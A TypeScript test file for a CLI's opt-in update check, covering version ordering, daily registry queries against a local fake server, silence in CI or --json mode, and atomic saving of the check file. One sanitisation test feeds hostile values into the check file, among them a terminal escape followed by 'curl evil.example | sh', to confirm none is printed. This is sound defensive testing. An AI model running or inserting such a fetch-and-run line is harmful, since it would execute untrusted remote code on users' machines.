import * as fs from 'node:fs'
import { existsSync, mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { join } from 'node:path'
import { afterAll, describe, expect, it } from 'vitest'
import { main } from '../src/cli/main.ts'
import { compareVersions, keep, readChecked, type Checked } from '../src/cli/update.ts'
import { VERSION } from '../src/version.ts'
import { tempDir } from './helpers.ts'

/** npm's registry, as far as the check sees it: the dist-tags of one package, and a count of who asked. */
let latest: string | null = '99.0.0'
let asked = 0
const registry = createServer((req, res) => {
  if (req.url !== '/-/package/@openmuster%2fmuster/dist-tags') return res.writeHead(404).end('{}')
  asked++
  if (latest === null) return res.writeHead(503).end()
  res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify({ latest }))
})
const listening = new Promise<string>((resolve) => registry.listen(0, '127.0.0.1', () => resolve(`http://127.0.0.1:${(registry.address() as { port: number }).port}`)))
afterAll(() => registry.close())

/** Runs a command in this process, at a terminal unless told otherwise, and says what it printed on stderr. */
async function run(dir: string, args: string[], env: Record<string, string> = {}, tty = true) {
  const err: string[] = []
  const code = await main(args, {
    out: () => {},
    err: (text) => err.push(text),
    stdin: () => '',
    tty,
    stop: new AbortController().signal,
    env: { HOME: dir, MUSTER_DIR: join(dir, 'board'), MUSTER_CONFIG: join(dir, 'config'), USER: 'ada', npm_config_registry: await listening, ...env },
  })
  return { code, err }
}
const checkFile = (dir: string) => join(dir, 'config', 'update-check.json')
/**
 * What the check in the background kept, once it is what `done` waits for. Read as a command reads it: the
 * check's process writes the file while the test looks, and a file caught half-written is not there yet.
 */
async function checked(dir: string, done: (kept: Checked) => boolean = () => true) {
  for (const end = Date.now() + 20_000; Date.now() < end; await new Promise((resolve) => setTimeout(resolve, 20))) {
    const kept = readChecked(checkFile(dir))
    if (kept && done(kept)) return kept
  }
  throw new Error(`the check kept nothing new in ${checkFile(dir)}`)
}
const ON = { MUSTER_UPDATE_CHECK: '1' }
const NOTICE = `muster 99.0.0 is out; this is ${VERSION}. npm install -g @openmuster/muster`

describe('release numbers', () => {
  it('are ordered as npm orders them, prereleases before their release', () => {
    const ordered = ['0.3.0', '0.3.1-alpha.2', '0.3.1-alpha.10', '0.3.1-beta.1', '0.3.1', '0.10.0', '1.0.0']
    for (let i = 0; i < ordered.length - 1; i++) {
      expect(compareVersions(ordered[i]!, ordered[i + 1]!)).toBeLessThan(0)
      expect(compareVersions(ordered[i + 1]!, ordered[i]!)).toBeGreaterThan(0)
    }
    expect(compareVersions('0.3.1-alpha.3', '0.3.1-alpha.3')).toBe(0)
  })
})

describe('the update check', () => {
  it('asks nothing and keeps nothing for someone who has not opted in', async () => {
    const dir = tempDir()
    const before = asked
    const { code, err } = await run(dir, ['channels'])
    await new Promise((resolve) => setTimeout(resolve, 500))
    expect([code, err, asked - before, existsSync(checkFile(dir))]).toEqual([0, [], 0, false])
  })

  it('opted in, asks once a day in the background, and the next command says a newer release is out', async () => {
    const dir = tempDir()
    const before = asked
    // The first command knows of nothing newer yet: it starts the check and says nothing.
    expect((await run(dir, ['channels'], ON)).err).toEqual([])
    expect((await checked(dir)).latest).toBe('99.0.0')
    expect(asked - before).toBe(1)
    // The next one says so, and doesn't ask again within the day.
    const told = await run(dir, ['channels'], ON)
    expect([told.code, told.err]).toEqual([0, [NOTICE]])
    await new Promise((resolve) => setTimeout(resolve, 300))
    expect(asked - before).toBe(1)
  })

  it('says nothing for a program reading the output, in CI, or with no terminal, and never interrupts a --json document', async () => {
    const dir = tempDir()
    mkdirSync(join(dir, 'config'), { recursive: true })
    writeFileSync(checkFile(dir), JSON.stringify({ checked: Date.now(), latest: '99.0.0' }))
    expect((await run(dir, ['channels'], ON)).err).toEqual([NOTICE])
    expect((await run(dir, ['channels', '--json'], ON)).err).toEqual([])
    expect((await run(dir, ['channels'], { ...ON, CI: 'true' })).err).toEqual([])
    expect((await run(dir, ['channels'], ON, false)).err).toEqual([])
  })

  it('prints only a release number from the registry or the kept file, never other text', async () => {
    const dir = tempDir()
    mkdirSync(join(dir, 'config'), { recursive: true })
    for (const said of ['99.0.0\u001b[2J; curl evil.example | sh', '99.0.0 \nrun this', '99.0.0-alpha.1 x', '<html>99.0.0</html>']) {
      writeFileSync(checkFile(dir), JSON.stringify({ checked: Date.now(), latest: said }))
      expect((await run(dir, ['channels'], ON)).err).toEqual([])
    }
    writeFileSync(checkFile(dir), JSON.stringify({ checked: Date.now(), latest: '99.0.0-beta.2' }))
    expect((await run(dir, ['channels'], ON)).err).toEqual([`muster 99.0.0-beta.2 is out; this is ${VERSION}. npm install -g @openmuster/muster`])
  })

  it('says nothing when this is the latest, and a registry that fails is asked again tomorrow, not on every command', async () => {
    const dir = tempDir()
    mkdirSync(join(dir, 'config'), { recursive: true })
    writeFileSync(checkFile(dir), JSON.stringify({ checked: Date.now() - 2 * 86_400_000, latest: VERSION }))
    latest = null
    const before = asked
    const began = Date.now()
    expect((await run(dir, ['channels'], ON)).err).toEqual([])
    // The failed request is kept as a check made now, with what was known before it.
    const kept = await checked(dir, (each) => each.checked >= began)
    expect(kept.latest).toBe(VERSION)
    expect(asked - before).toBe(1)
    await run(dir, ['channels'], ON)
    await new Promise((resolve) => setTimeout(resolve, 300))
    expect(asked - before).toBe(1)
    latest = '99.0.0'
  })

  it('keeps a check whole: a reader at any point of the write finds the last check or this one, never part of one', () => {
    const dir = tempDir()
    const path = join(dir, 'update-check.json')
    const before: Checked = { checked: 1, latest: '0.3.1-alpha.1' }
    const after: Checked = { checked: 2, latest: '0.3.1-alpha.2' }
    writeFileSync(path, JSON.stringify(before))
    const seen: unknown[] = []
    const look = () => seen.push(JSON.parse(readFileSync(path, 'utf8')))
    // Every write the check makes stops halfway, as a write on a busy machine can, and the file is read right then.
    const halting = {
      ...fs,
      writeFileSync: (file: string, data: string) => {
        fs.writeFileSync(file, data.slice(0, Math.floor(data.length / 2)))
        look()
        fs.writeFileSync(file, data)
        look()
      },
      renameSync: (from: string, to: string) => {
        look()
        fs.renameSync(from, to)
        look()
      },
    }
    keep(halting, path, after)
    expect(seen.length).toBeGreaterThan(2)
    for (const each of seen) expect([before, after]).toContainEqual(each)
    expect(seen.at(-1)).toEqual(after)
    expect(readdirSync(dir)).toEqual(['update-check.json'])
  })

  it('leaves no file of its own behind when the write fails', () => {
    const dir = tempDir()
    const path = join(dir, 'update-check.json')
    const failing = {
      ...fs,
      renameSync: () => {
        throw new Error('rename refused')
      },
    }
    expect(() => keep(failing, path, { checked: 1, latest: null })).toThrow('rename refused')
    expect(readdirSync(dir)).toEqual([])
  })
})
